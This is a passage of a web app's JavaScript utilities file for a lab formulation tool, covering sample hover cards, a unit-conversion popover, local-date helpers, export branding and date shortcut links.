  // came back fully pass vs at-least-one-fail. Helpers from testing.js
  // are loaded later than utils.js, so guard for them.
  let passCount = 0, failCount = 0;
  tests.forEach(t => {
    const status = (typeof _testRollupStatus === 'function')
      ? _testRollupStatus(t.measurements, t.templateId, t) : null;
    if (status === 'pass') passCount++;
    else if (status === 'fail') failCount++;
  });
  const sBadge = (typeof sampleStatusBadge === 'function' && s.status)
    ? sampleStatusBadge(s.status) : '';
  return `
    <div class="sample-popover-title">${esc(s.uid || '(no UID)')}</div>
    ${s.name ? `<div style="font-size:12.5px;font-weight:600;color:var(--text);margin-top:2px">${esc(s.name)}</div>` : ''}
    ${f ? `<div style="font-size:11.5px;color:var(--primary);margin-top:2px">${esc(f.name)}</div>` : ''}
    ${b ? `<div style="font-size:11px;color:var(--text-muted);margin-top:1px">Batch: ${esc(b.uid || b.id)}</div>` : ''}
    <div class="sample-popover-meta">${sBadge}</div>
    ${s.preparedDate ? `<div style="font-size:11.5px;color:var(--text-muted);margin-top:2px">Prepared ${esc(s.preparedDate)}</div>` : ''}
    ${s.preparedBy   ? `<div style="font-size:11.5px;color:var(--text-muted);margin-top:1px">By ${esc(s.preparedBy)}</div>` : ''}
    <div class="sample-popover-stats">
      <div><strong>${tests.length}</strong> test${tests.length===1?'':'s'}</div>
      ${s.quantity != null ? `<div><strong>${esc(String(s.quantity))}</strong> ${esc(s.unit || '')}</div>` : ''}
      ${passCount ? `<div style="color:var(--dk-green-fg, #16a34a)"><strong>${passCount}</strong> pass</div>` : ''}
      ${failCount ? `<div style="color:var(--dk-red-fg, #dc2626)"><strong>${failCount}</strong> fail</div>` : ''}
    </div>
    <div class="sample-popover-footer">
      <a onclick="navigate('sample-detail','${s.id}');_hideSamplePopover()">Open detail <span style="display:inline-block;width:10px;height:10px;background:currentColor;vertical-align:-1px;margin-left:4px;-webkit-mask:url(icns-svg/arrows/arrow-E.svg?v=849ef8ad3d) center/contain no-repeat;mask:url(icns-svg/arrows/arrow-E.svg?v=849ef8ad3d) center/contain no-repeat"></span></a>
    </div>`;
}

function _showSamplePopover(targetEl) {
  if (!targetEl) return;
  const sampleId = targetEl.dataset.samplePopoverId;
  if (!sampleId) return;
  const pop = _ensureSamplePopover();
  pop.innerHTML = _renderSamplePopoverContent(sampleId);
  pop.classList.add('on');
  _flPlacePopover(pop, targetEl);
  _samplePopoverActiveTarget = targetEl;
  // Async: if this sample has an image attachment (a photo of the
  // physical sample is the canonical use case), inject a thumbnail.
  _popoverInjectImage(pop, 'sample', sampleId, targetEl);
}

function _hideSamplePopover() {
  if (_samplePopoverEl) _samplePopoverEl.classList.remove('on');
  _samplePopoverActiveTarget = null;
}

function _scheduleHideSamplePopover(delay) {
  if (_samplePopoverHideTimer) clearTimeout(_samplePopoverHideTimer);
  _samplePopoverHideTimer = setTimeout(() => { _hideSamplePopover(); _samplePopoverHideTimer = null; }, delay);
}


(function _initSampleCellPopover() {
  if (typeof document === 'undefined' || window._sampleCellPopoverInit) return;
  window._sampleCellPopoverInit = true;
  document.addEventListener('mouseover', (e) => {
    const link = e.target?.closest?.('[data-sample-popover-id]');
    if (!link) return;
    if (link === _samplePopoverActiveTarget) return;
    if (_samplePopoverHideTimer) { clearTimeout(_samplePopoverHideTimer); _samplePopoverHideTimer = null; }
    if (_samplePopoverShowTimer) clearTimeout(_samplePopoverShowTimer);
    _samplePopoverShowTimer = setTimeout(() => { if (_flHoverStillOn(link)) _showSamplePopover(link); }, 400);
  });
  document.addEventListener('mouseout', (e) => {
    const link = e.target?.closest?.('[data-sample-popover-id]');
    if (!link) return;
    if (_samplePopoverShowTimer) { clearTimeout(_samplePopoverShowTimer); _samplePopoverShowTimer = null; }
    _scheduleHideSamplePopover(150);
  });
  window.addEventListener('scroll', _hideSamplePopover, true);
  window.addEventListener('resize', _hideSamplePopover);
})();

// ── Hover cards never stick (build 37r) ─────────────────────────────────────
// The formula and sample cards closed on "mouse left the link". When the page
// changed under the pointer (a row click that navigates, a shortcut, a sync
// redraw), the link was removed from the page, the browser reports no
// mouseout for a removed node, and the card stayed on screen over the next
// view until a scroll (Jun, 2026-09-29: "sticky, illusive"). The small data-tip
// tooltips already guard for this; these cards now do too:
//  - a card never opens for a link that is gone or no longer under the pointer;
//  - once the pointer moves, a card whose link is gone closes at once, and one
//    the pointer is over neither its link nor itself closes after a beat
//    (the beat lets the pointer cross the gap into the card);
//  - any page change (navigate) and any click outside a card close them.
function _flHoverStillOn(link) {
  if (!link || !link.isConnected) return false;
  try { return link.matches(':hover'); } catch (_) { return true; }
}
function flHideHoverCards() {
  if (_formulaPopoverShowTimer) { clearTimeout(_formulaPopoverShowTimer); _formulaPopoverShowTimer = null; }
  if (_samplePopoverShowTimer) { clearTimeout(_samplePopoverShowTimer); _samplePopoverShowTimer = null; }
  _hideFormulaPopover();
  _hideSamplePopover();
}
(function _flHoverCardGuard() {
  if (typeof document === 'undefined') return;
  const cards = () => [
    [_formulaPopoverEl, () => _formulaPopoverActiveTarget, _hideFormulaPopover, _scheduleHidePopover, '[data-formula-popover-id]', () => _formulaPopoverHideTimer],
    [_samplePopoverEl, () => _samplePopoverActiveTarget, _hideSamplePopover, _scheduleHideSamplePopover, '[data-sample-popover-id]', () => _samplePopoverHideTimer],
  ];
  document.addEventListener('mousemove', (e) => {
    for (const [el, target, hide, later, sel, pending] of cards()) {
      if (!el || !el.classList.contains('on')) continue;
      const t = target();
      if (!t || !t.isConnected) { hide(); continue; }
      const over = e.target && (el.contains(e.target) || (e.target.closest && e.target.closest(sel) === t));
      if (!over && !pending()) later(150);   // one pending hide, not re-armed by every move
    }
  }, true);
  document.addEventListener('click', (e) => {
    for (const [el, , hide] of cards()) {
      if (el && el.classList.contains('on') && !(e.target && el.contains(e.target))) hide();
    }
  }, true);
})();

// ============================================================
// AMOUNT UNIT-CONVERSION POPOVER (composition table)
// ------------------------------------------------------------
// Click an amount value in the composition table to see it
// expressed in other units — no manual conversion, no extra
// column. Click-to-open (not hover) so it's deliberate and
// doesn't fire while scanning the table. Closes on outside
// click, scroll, or Escape.
// ============================================================
let _amtConvEl = null;

// Format a converted value compactly: big numbers get thousands
// separators, small numbers get enough precision to stay useful,
// very small numbers fall back to scientific notation.
function _amtConvFmt(v) {
  if (!isFinite(v)) return '—';
  const a = Math.abs(v);
  if (a === 0) return '0';
  if (a >= 1000) return flFormatNumber(v, { maximumFractionDigits: 1 });
  // 4 significant figures, rendered as a PLAIN decimal — never
  // scientific notation (so 5e-4 shows as "0.0005", not "5.00e-4").
  const sig = Number(v.toPrecision(4));
  let s = String(sig);
  if (/e/i.test(s)) {
    // toString fell back to an exponent for a very small value —
    // force fixed-point with enough decimals to keep 4 sig figs.
    const decimals = Math.min(20, Math.max(0, 3 - Math.floor(Math.log10(a))));
    s = sig.toFixed(decimals);
  }
  return s.includes('.') ? s.replace(/\.?0+$/, '') : s;
}

function _showAmountConvert(el) {
  if (!el) return;
  const amt  = el.dataset.amt;
  const unit = el.dataset.unit || '';
  const ing  = el.dataset.ing ? (db.ingredients || []).find(i => i.id === el.dataset.ing) : null;
  // If the row is part of a formulation that has Scale-to-batch active,
  // pass the batch size to amountConversions so wt%/vol% rows materialize
  // into absolute equivalents instead of returning the "depends on batch
  // size" dead-end note.
  let convOpts = null;
  const fId = el.dataset.formulaId;
  if (fId && typeof _compScale !== 'undefined' && _compScale[fId] && _compScale[fId].amount > 0) {
    convOpts = { batchAmount: _compScale[fId].amount, batchUnit: _compScale[fId].unit };
  }
  const conv = (typeof amountConversions === 'function') ? amountConversions(amt, unit, ing, convOpts) : null;
  if (!conv) return;
  if (!_amtConvEl) {
    _amtConvEl = document.createElement('div');
    _amtConvEl.className = 'amt-conv-popover';
    document.body.appendChild(_amtConvEl);
  }
  const rowsHtml = (rows) => rows.map(r =>
    `<div class="amt-conv-row"><span class="amt-conv-val">${_amtConvFmt(r.value)}</span><span class="amt-conv-unit">${esc(r.unit)}</span></div>`
  ).join('');
  let body = `<div class="amt-conv-title">${esc(String(conv.source.value))} ${esc(conv.source.unit)}</div>`;
  if (conv.same.length) body += `<div class="amt-conv-grid">${rowsHtml(conv.same)}</div>`;
  if (conv.cross) {
    body += `<div class="amt-conv-cross-label"><span style="display:inline-block;width:11px;height:11px;background:currentColor;vertical-align:-1px;margin-right:4px;-webkit-mask:url(icns-svg/arrows/bidir-horizontal.svg?v=d02365074b) center/contain no-repeat;mask:url(icns-svg/arrows/bidir-horizontal.svg?v=d02365074b) center/contain no-repeat"></span>${esc(conv.cross.label)}</div>`;
    body += `<div class="amt-conv-grid">${rowsHtml(conv.cross.rows)}</div>`;
  }
  if (conv.note) body += `<div class="amt-conv-note">${esc(conv.note)}</div>`;
  _amtConvEl.innerHTML = body;
  _amtConvEl.classList.add('on');
  // Position below the clicked value, flipping above if needed.
  const rect = el.getBoundingClientRect();
  const pr = _amtConvEl.getBoundingClientRect();
  const vw = window.innerWidth, vh = window.innerHeight, pad = 8;
  let top  = rect.bottom + 6;
  let left = rect.left;
  if (left + pr.width > vw - pad) left = vw - pr.width - pad;
  if (left < pad) left = pad;
  if (top + pr.height > vh - pad) top = Math.max(pad, rect.top - pr.height - 6);
  _amtConvEl.style.left = left + 'px';
  _amtConvEl.style.top  = top + 'px';
}

function _hideAmountConvert() {
  if (_amtConvEl) _amtConvEl.classList.remove('on');
}

(function _initAmountConvert() {
  if (typeof document === 'undefined' || window._amtConvInit) return;
  window._amtConvInit = true;
  // Outside-click closes the popover.
  document.addEventListener('click', (e) => {
    if (!_amtConvEl || !_amtConvEl.classList.contains('on')) return;
    if (e.target?.closest?.('.amt-conv-popover') || e.target?.closest?.('.amt-convert')) return;
    _hideAmountConvert();
  });
  document.addEventListener('keydown', (e) => { if (e.key === 'Escape') _hideAmountConvert(); });
  window.addEventListener('scroll', _hideAmountConvert, true);
  window.addEventListener('resize', _hideAmountConvert);
})();

// Today as YYYY-MM-DD in the user's LOCAL time zone (build 32t). The app
// used new Date().toISOString().slice(0, 10) in ~40 places — that's the UTC
// date, which in the Americas' evening is already tomorrow: a lot received at
// 8 pm Central defaulted to the next day, and exports were named for it.
function flTodayIso(d) {
  d = d || new Date();
  return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
}
// Re-render without rebuilding what didn't change (25 Oct: with browser translation on, every Analyze redraw flashed
// the whole overlay back to English). Each element keeps the source it was built from; on the next render one whose
// source is the same is left in place (its translation, scroll and state with it), one whose own tag and attributes
// are the same is patched inside, anything else is replaced. A level whose shape changed is rebuilt whole.
function flPatchHtml(box, html, depth) {
  const tpl = document.createElement('template'); tpl.innerHTML = html;
  _flPatchKids(box, tpl.content, depth == null ? 6 : depth);
}
function _flAttrsOf(n) { let s = ''; for (const a of n.attributes) s += a.name + '=' + a.value + '\u0001'; return s; }
function _flMarkSrc(n, depth) {
  if (n.nodeType === 1) { n._flSrc = n.outerHTML; n._flAttrs = _flAttrsOf(n); if (depth > 0) for (const c of n.childNodes) _flMarkSrc(c, depth - 1); n._flPatched = depth > 0; }
  else n._flSrc = n.nodeValue;
}
function _flPatchKids(box, frag, depth) {
  const nk = [...frag.childNodes], ok = [...box.childNodes];
  if (depth <= 0 || !box._flPatched || nk.length !== ok.length) {
    nk.forEach(n => _flMarkSrc(n, depth - 1)); box.replaceChildren(...nk); box._flPatched = true; return;
  }
  nk.forEach((n, i) => {
    const o = ok[i];
    if (n.nodeType !== o.nodeType || (n.nodeType === 1 && n.tagName !== o.tagName)) { _flMarkSrc(n, depth - 1); box.replaceChild(n, o); return; }
    if (n.nodeType !== 1) { if (o._flSrc !== n.nodeValue) { n._flSrc = n.nodeValue; box.replaceChild(n, o); } return; }
    const src = n.outerHTML;
    if (o._flSrc === src) return;                                   // unchanged: keep it
    if (depth > 1 && o._flAttrs === _flAttrsOf(n)) { _flPatchKids(o, n, depth - 1); o._flSrc = src; return; }
    _flMarkSrc(n, depth - 1); box.replaceChild(n, o);
  });
}
// "Last tested" (25 Oct): the latest test date per formula, batch and sample, from one pass over the test reports
// (the date the test was run; reports in Trash are gone from the list). Cached until the data changes.
let _flLTIdx = null, _flLTSig = '';
function flLastTestedIndex() {
  const d = (typeof db !== 'undefined' && db) || {}, tests = d.testResults || [], samples = d.samples || [], batches = d.batches || [];
  let sig = tests.length + ',' + samples.length + ',' + batches.length;
  let latestTouch = ''; for (const t of tests)   // counts alone miss an edited date: the latest touch joins the key
     { const u = t && (t.updatedAt || t.testDate || t.createdAt || ''); if (u > latestTouch) latestTouch = u; }
  sig += ',' + latestTouch;
  if (_flLTIdx && sig === _flLTSig) return _flLTIdx;
  const sById = new Map(samples.map(x => [x.id, x])), bById = new Map(batches.map(x => [x.id, x]));
  const formula = new Map(), batch = new Map(), sample = new Map();
  const bump = (m, k, v) => { if (k && (!m.has(k) || v > m.get(k))) m.set(k, v); };
  for (const t of tests) {
    if (!t) continue;
    const day = t.testDate ? String(t.testDate).slice(0, 10) : flLocalDay(t.createdAt); if (!day) continue;   // createdAt: its local day
    const s = sById.get(t.sampleId), b = s && bById.get(s.batchId);
    bump(sample, t.sampleId, day);
    bump(batch, (s && s.batchId) || t.batchId, day);
    bump(formula, (s && s.formulationId) || (b && b.formulationId) || t.formulationId, day);
  }
  _flLTIdx = { formula, batch, sample }; _flLTSig = sig;
  return _flLTIdx;
}
// A Last tested cell: the date, with how long ago on hover; never tested says so.
function flLastTestedHtml(day) {
  if (!day) return '<span style="color:var(--dk-faint, #94a3b8)">' + flMsg('ui.util.never', null, "Never") + '</span>';
  const days = Math.max(0, Math.round((Date.now() - Date.parse(day + 'T12:00:00')) / 86400000));
  return `<span title="${days === 0 ? flMsg('ui.util.today', null, "Today") : days === 1 ? flMsg('ui.util.yesterday', null, "Yesterday") : flMsg('ui.util.days_ago', { n: days }, days + ' days ago')}" style="white-space:nowrap">${esc(day)}</span>`;
}
// "Made with TTLab" on saved images (Jun, 24 Oct: "add formlab branding to all plot prints and save images"): a thin
// strip added under the capture, in its own background, with a small mark in the right corner, so it never covers data.
// Free always; Pro and Team can hide it (flBrandOn). Returns a promise of the canvas to save.
let _flBrandIcon = null;
// Hidden only in a paid, cloud workspace whose setting says so (exportMark: false, Lab defaults › Exports; settings.edit).
// Free, Local and lapsed workspaces always carry it, whatever is stored (Team session's design, Jun 24 Oct).
function flBrandHidden() {
  if (typeof hasFeature === 'function' && !hasFeature('export.hideMark')) return false;
  if (typeof flIsLocalMode === 'function' && flIsLocalMode()) return false;
  return !!(typeof db !== 'undefined' && db && db.exportMark === false);
}
// The in-page print mark is a page-margin box (css/styles.css), which no body class reaches: hiding it adds a later @page rule.
if (typeof window !== 'undefined') window.addEventListener('beforeprint', () => { try {
  const off = flBrandHidden(); document.body.classList.toggle('fl-brand-off', off);
  let st = document.getElementById('fl-brand-off-css');
  if (off && !st) { st = document.createElement('style'); st.id = 'fl-brand-off-css'; st.textContent = '@media print{@page{@bottom-left{content:none}}}'; document.head.appendChild(st); }
  else if (!off && st) st.remove();
} catch (_) {} });
function flBrandOn() {
  try { if (typeof flBrandHidden === 'function' && flBrandHidden()) return false; } catch (_) {}
  return true;
}
// Printed pages (Jun, 29 Oct): "Page 2 of 5" bottom-right on every page, and the "Made with TTLab" mark bottom-left
// (unless the workspace hid it), so the two never meet. For documents printed in their own window or frame.
function flPrintPageCss() {
  const f = 'font:9px -apple-system,Helvetica,Arial,sans-serif;color:var(--dk-faint, #94a3b8)';
  return `@page{@bottom-right{content:"Page " counter(page) " of " counter(pages);${f}}${flBrandOn() ? `@bottom-left{content:"Made with TTLab";${f}}` : ''}}`;
}
function flBrandCanvas(canvas, scale, bg) {
  if (!canvas || !flBrandOn()) return Promise.resolve(canvas);
  if (!_flBrandIcon) { _flBrandIcon = new Image(); _flBrandIcon.src = '/icns-svg/formlab-logos/favicon-blue.png?v=e7260577ac'; }
  const img = _flBrandIcon;
  const ready = img.complete ? Promise.resolve() : new Promise(r => { img.addEventListener('load', r, { once: true }); img.addEventListener('error', r, { once: true }); setTimeout(r, 800); });
  return ready.then(() => {
    const k = scale || 2, H = Math.round(22 * k);
    const out = document.createElement('canvas');
    out.width = canvas.width; out.height = canvas.height + H;
    const ctx = out.getContext('2d');
    ctx.fillStyle = bg || '#ffffff'; ctx.fillRect(0, 0, out.width, out.height);
    ctx.drawImage(canvas, 0, 0);
    const dark = /^#(0f172a|1f2937|111827)/i.test(bg || '');
    const text = 'Made with TTLab', fs = Math.round(10.5 * k), icon = Math.round(12 * k), pad = Math.round(10 * k), gap = Math.round(5 * k);
    ctx.font = `600 ${fs}px -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif`;
    ctx.textBaseline = 'middle'; ctx.textAlign = 'right';
    const cy = canvas.height + H / 2, tw = ctx.measureText(text).width;
    ctx.fillStyle = dark ? 'rgba(203,213,225,0.75)' : 'rgba(100,116,139,0.85)';
    ctx.fillText(text, out.width - pad, cy);
    if (img.naturalWidth) { ctx.globalAlpha = 0.9; ctx.drawImage(img, out.width - pad - tw - gap - icon, cy - icon / 2, icon, icon); ctx.globalAlpha = 1; }
    return out;
  });
}
// A toggle row that stands in for a short <select> (24 Oct, Jun: "expand the options out to save clicks"): lights the
// clicked .asm-toggle in its group and, given an input id, writes the button's data-v there and fires 'change', so
// code that reads the old select's value keeps working.
function flSegPick(btn, inputId) {
  if (!btn || !btn.parentElement) return;
  btn.parentElement.querySelectorAll('.asm-toggle, .fl-seg').forEach(b => { const on = b === btn; b.classList.toggle('on', on); b.setAttribute('aria-pressed', String(on)); });
  const el = inputId ? document.getElementById(inputId) : null;
  if (el) { el.value = btn.dataset.v; el.dispatchEvent(new Event('change', { bubbles: true })); }
}
// The local calendar day of a stored time (build 37f). The server and the
// records keep times in UTC ("2026-10-24T01:30:00Z" is 8:30 pm on the 23rd in
// Central), and String(createdAt).slice(0, 10) showed the UTC day: tomorrow, in
// the Americas' evening. A plain date ("2026-10-23", a test date, a prepared
// date) is a calendar day already and comes back as it is.
function flLocalDay(v) {
  if (v == null || v === '') return '';
  if (typeof v === 'string' && /^\d{4}-\d{2}-\d{2}$/.test(v.trim())) return v.trim();
  const d = v instanceof Date ? v : new Date(v);
  return isNaN(d.getTime()) ? String(v).slice(0, 10) : flTodayIso(d);
}
// A stored time as the app shows dates: local "2026-11-28 15:30" (dogfooding 28 Nov: requests read
// "11/28/2026, 3:30:40 PM" and the review bar "Nov 28, 03:34 PM", beside 2026-11-28 everywhere else).
function flFmtDateTime(v) {
  if (v == null || v === '') return '';
  const d = v instanceof Date ? v : new Date(v);
  if (isNaN(d.getTime())) return String(v);
  return `${flTodayIso(d)} ${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}`;
}
// The local date and time for a file name: 2026-10-23-20-30-05 (it was the UTC one).
function flLocalStamp(d) {
  d = d || new Date();
  return `${flTodayIso(d)}-${[d.getHours(), d.getMinutes(), d.getSeconds()].map(n => String(n).padStart(2, '0')).join('-')}`;
}

// A quiet text action on a form field's label line, in the date shortcuts' small grey style (Jun, 30 Nov: "change upload to
// a subtle text button like in equipment? in other form fill like modal too?"). A span with role="button", not a <button>:
// a <label> adopts a button inside it as its control. links: [{ text, onclick, title, href, disabled }].
function flQuietLinksHtml(links) {
  const esc_ = s => String(s == null ? '' : s).replace(/[&"<>]/g, c => ({ '&': '&amp;', '"': '&quot;', '<': '&lt;', '>': '&gt;' }[c]));
  const one = l => l.href
    ? `<a class="fl-dq-link" href="${esc_(l.href)}" target="_blank" rel="noopener"${l.title ? ` title="${esc_(l.title)}"` : ''}>${esc_(l.text)}</a>`
    : `<span class="fl-dq-link" role="button" tabindex="${l.disabled ? -1 : 0}"${l.disabled ? ' aria-disabled="true" style="opacity:.45;cursor:default"' : ` onclick="${esc_(l.onclick)}" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();this.click();}"`}${l.title ? ` title="${esc_(l.title)}"` : ''}>${esc_(l.text)}</span>`;
  return `<span class="fl-dq">${(links || []).filter(Boolean).map(one).join('<span class="fl-dq-sep" aria-hidden="true">·</span>')}</span>`;
}
// ── Date shortcuts (build 37f) ──────────────────────────────────────────────
// Quiet grey links under the date boxes where typing a date is real work:
// expiry ("+6 mo · +1 yr" counted from the received / effective date, which is
// how shelf life works), project end dates (from the start), and "Now" for the
// optional time boxes. Deliberately NOT on boxes that already start at today.
// At most 3 links; always visible (hover-only is undiscoverable and fails on
// touch). A link that counts from another box is greyed out until that box has
// a date.
//   flDateQuickHtml('lot-expiry', { from: 'lot-received', add: [[6,'m'],[1,'y'],[2,'y']] })
//   flDateQuickHtml('tr-date', { now: 'tr-time' })
// `from` may list several ids, comma-separated; the first with a date is used.
function _flDqLabel(n, u) { return '+' + n + (u === 'm' ? ' mo' : u === 'y' ? ' yr' : ' d'); }
function flDateQuickHtml(targetId, opts) {
  opts = opts || {};
  const from = opts.from || '';
  const esc_ = s => String(s).replace(/[&"<>]/g, c => ({ '&': '&amp;', '"': '&quot;', '<': '&lt;', '>': '&gt;' }[c]));
  const links = opts.now
    ? [`<span class="fl-dq-link" role="button" tabindex="0" onclick="flDateQuickNow(event,'${esc_(targetId)}','${esc_(opts.now)}')" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();this.click();}" title="Set to the current date and time">Now</span>`]
    : (opts.add || []).slice(0, 3).map(([n, u]) =>
        `<span class="fl-dq-link" role="button" tabindex="0" onclick="flDateQuickAdd(event,'${esc_(targetId)}',${+n},'${u}')" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();this.click();}">${_flDqLabel(n, u)}</span>`);
  if (!links.length) return '';
  // Spans with role="button", not <button>s: these sit inside the field's
  // <label>, and a label adopts the first button inside it as its control,
  // so hovering "+1 yr" also lit "+3 mo" and clicking the label text pressed
  // it (Jun, 2026-09-29). A span is not labelable; Enter / Space still work.
  _flDqInstall();
  // The boxes it counts from are in the same, not-yet-inserted markup, so it
  // can't be judged here: that drew every "+N" greyed until the other date was
  // edited (37j). Judge it once the form is on the page.
  if (from && typeof setTimeout === 'function') setTimeout(_flDqSweep, 0);
  // Judged once the form is on the page: on the label line, or under the box when they'd overrun it (_flDqPlace).
  if (!opts.now && typeof setTimeout === 'function') setTimeout(_flDqPlace, 0);
  const title = from ? (opts.fromLabel ? ` title="Counted from the ${esc_(opts.fromLabel)}"` : '') : '';
  return `<span class="fl-dq" data-dq-for="${esc_(targetId)}"${from ? ` data-dq-from="${esc_(from)}"` : ''}${title}>${links.join('<span class="fl-dq-sep" aria-hidden="true">·</span>')}</span>`;
}
// The base date for "+N": the first `from` box with a value, else today when
// the shortcut has no `from`. Null when a `from` box is named but still empty.
function _flDqBase(from) {
  if (!from) return flTodayIso();
  for (const id of String(from).split(',')) {
    const el = typeof document !== 'undefined' ? document.getElementById(id.trim()) : null;
    if (el && /^\d{4}-\d{2}-\d{2}$/.test(el.value || '')) return el.value;
  }
  return null;
}
// Calendar months, clamped to the month's last day (Jan 31 + 1 mo = Feb 28/29).
function flDateAddIso(iso, n, unit) {
  const [y, m, d] = String(iso).split('-').map(Number);
  if (unit === 'd') return flTodayIso(new Date(y, m - 1, d + n));
  const months = unit === 'y' ? n * 12 : n;
  const first = new Date(y, m - 1 + months, 1);
  const last = new Date(first.getFullYear(), first.getMonth() + 1, 0).getDate();
  return flTodayIso(new Date(first.getFullYear(), first.getMonth(), Math.min(d, last)));
}
function _flDqSet(el, v) {
  if (!el) return;
  el.value = v;
  el.dispatchEvent(new Event('input', { bubbles: true }));
  el.dispatchEvent(new Event('change', { bubbles: true }));
}
function flDateQuickAdd(ev, targetId, n, unit) {
  if (ev) { ev.preventDefault(); ev.stopPropagation(); }
  const wrap = ev && ev.currentTarget && ev.currentTarget.closest ? ev.currentTarget.closest('.fl-dq') : null;
  const base = _flDqBase(wrap ? wrap.getAttribute('data-dq-from') : '');
  if (!base) return;   // greyed: the date it counts from is still empty
  _flDqSet(document.getElementById(targetId), flDateAddIso(base, n, unit));
}
function flDateQuickNow(ev, dateId, timeId) {
  if (ev) { ev.preventDefault(); ev.stopPropagation(); }
  const d = new Date();
  _flDqSet(document.getElementById(dateId), flTodayIso(d));
  _flDqSet(document.getElementById(timeId), `${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}`);
}
// "Last 30 d / 90 d / 1 yr / All" for a filter's date range: a ROLLING window
// (Jun, 2026-10-12: "when Last … is chosen, should we also fill in to Date?").
// `fn` is the global that applies it, called with the preset ('30' / '90' /
// '365', or '' for All dates); the page keeps the preset and fills BOTH boxes
// from flDateRangeFromPreset() each time it draws, so "Last 30 days" stays the
// last 30 days tomorrow instead of freezing on today's dates. `current` is the
// kept preset: the menu shows it. Typing a date by hand drops the preset.
function flDateRangeFromPreset(preset) {
  const n = Math.round(+preset);
  if (!(n > 0)) return null;
  const to = flTodayIso();
  return { from: flDateAddIso(to, -n, 'd'), to };
}
function flDateRangeQuickHtml(fn, label, current) {
  const cur = ['30', '90', '365'].includes(String(current || '')) ? String(current) : '';
  const o = (v, t) => `<option value="${v}"${v === cur ? ' selected' : ''}>${t}</option>`;
  return `<select data-fl-form-dd="asis" class="fl-dq-range" aria-label="${label || 'Quick date range'}" title="Quick range"
    onchange="if(this.value){${fn}(this.value==='all'?'':this.value);}">
    <option value=""${cur ? ' disabled' : ' selected'}>Last…</option>${o('30', '30 days')}${o('90', '90 days')}${o('365', '1 year')}${o('all', 'All dates')}</select>`;
}
// Grey / un-grey every shortcut on the page from the boxes it counts from.
// "+N" shortcuts on the label line, over their date box (23d). When the field name and the links don't fit the box's
// width, they overrun it a little (up to 24px, the label widens) or, past that, move under the box (Jun, 30 Nov: "move
// it under only when it exceed box too much"). "Now" (date / time pairs) is never moved.
const _FL_DQ_SLACK = 24;
function _flDqPlace() {
  if (typeof document === 'undefined') return;
  document.querySelectorAll('label .fl-dq[data-dq-for]:not(.fl-dq-below)').forEach(dq => {
    if (/Now/.test(dq.textContent)) return;
    const box = document.getElementById(dq.getAttribute('data-dq-for'));
    const label = dq.closest('label');
    if (!box || !label || !dq.offsetWidth) return;   // hidden (e.g. a failed calibration's Next due): nothing to judge
    let node = dq;   // a wrapper the form toggles (Log calibration's #eq-cal-due-quick) moves with it
    while (node.parentElement && node.parentElement !== label) node = node.parentElement;
    let textW = 0;
    try { const r = document.createRange(); r.setStart(label, 0); r.setEndBefore(node); textW = r.getBoundingClientRect().width; } catch (_) { return; }
    const need = textW + 10 + dq.offsetWidth, boxW = box.getBoundingClientRect().width;
    if (!boxW || need <= boxW) return;
    if (need <= boxW + _FL_DQ_SLACK) { label.style.maxWidth = Math.ceil(need + 2) + 'px'; return; }
    dq.classList.add('fl-dq-below');
    box.after(node);
  });
}
function _flDqSweep() {
  if (typeof document === 'undefined') return;
  document.querySelectorAll('.fl-dq[data-dq-from]').forEach(w => w.classList.toggle('is-off', !_flDqBase(w.getAttribute('data-dq-from'))));
}
// One listener for the whole app: when a box that shortcuts count from
// changes, re-grey / un-grey the shortcuts that depend on it.
let _flDqInstalled = false;
function _flDqInstall() {
  if (_flDqInstalled || typeof document === 'undefined') return;
  _flDqInstalled = true;
  const sync = (e) => {
    const id = e && e.target && e.target.id;
    if (!id) return;
    document.querySelectorAll('.fl-dq[data-dq-from]').forEach(w => {
      const ids = w.getAttribute('data-dq-from').split(',').map(x => x.trim());
      if (ids.indexOf(id) >= 0) w.classList.toggle('is-off', !_flDqBase(w.getAttribute('data-dq-from')));
    });
  };
  document.addEventListener('input', sync, true);
  document.addEventListener('change', sync, true);
}

// ── "Browse examples" pickers (Step Presets, Equipment, Test Methods, Test
// Panels; build 32r) ──────────────────────────────────────────────────────
// Shared by all four: a stable order (group in the pill order, then A–Z;
// the JSON files had later additions tacked onto the end of their group),
// group headings in the unfiltered "All" view, and "In library" marking.
// An example counts as in the library when a record carries its exampleKey
// (stamped on import from 32r, so it survives a rename) or has the same name
// (older imports, or a record the user made themselves under that name).
function _flExNorm(s) { return String(s || '').trim().toLowerCase(); }
function _flExCmp(a, b) { return String(a || '').localeCompare(String(b || ''), undefined, { numeric: true, sensitivity: 'base' }); }

function flExSort(list, groupOrder, groupOf, subOf) {
  const order = groupOrder || [];
  const gi = x => { const i = order.indexOf(groupOf(x)); return i < 0 ? order.length : i; };
  return (list || []).slice().sort((a, b) =>
    gi(a) - gi(b) || _flExCmp(groupOf(a), groupOf(b))
    || (subOf ? _flExCmp(subOf(a), subOf(b)) : 0) || _flExCmp(a.name, b.name));
}

function flExLibIndex(records) {
  const keys = new Set(), names = new Set();
  (records || []).forEach(r => {
    if (!r) return;
    if (r.exampleKey) keys.add(r.exampleKey);
    if (r.name) names.add(_flExNorm(r.name));
  });
  return { keys, names };
}

function flExInLib(ex, idx) {
  return !!(ex && idx && (idx.keys.has(ex.key) || idx.names.has(_flExNorm(ex.name))));
}

// Rows in the given (sorted) order, with a heading each time the group
// changes. `grouped` false (a single group is picked) → rows only.
function flExListHtml(items, grouped, groupOf, rowHtml) {
  let last = null, html = '';
  items.forEach((it, i) => {
    const g = groupOf(it);
    if (grouped && g !== last) {
      let n = 0; for (let j = i; j < items.length && groupOf(items[j]) === g; j++) n++;
      html += `<div class="fl-ex-group"><span>${esc(g || 'Other')}</span><span class="fl-ex-group-n">${n}</span></div>`;
      last = g;
    }
    html += rowHtml(it);
  });
  return html;
}

function flExInLibBadgeHtml() {
  return '<span class="fl-ex-inlib" data-tip="A record with this name (or imported from this example) is already in your library. Importing again adds a second copy.">In library</span>';
}

// "Hide the N already in your library" — nothing when none are.
function flExLibToggleHtml(nIn, hideOn, handler) {
  if (!nIn) return '';
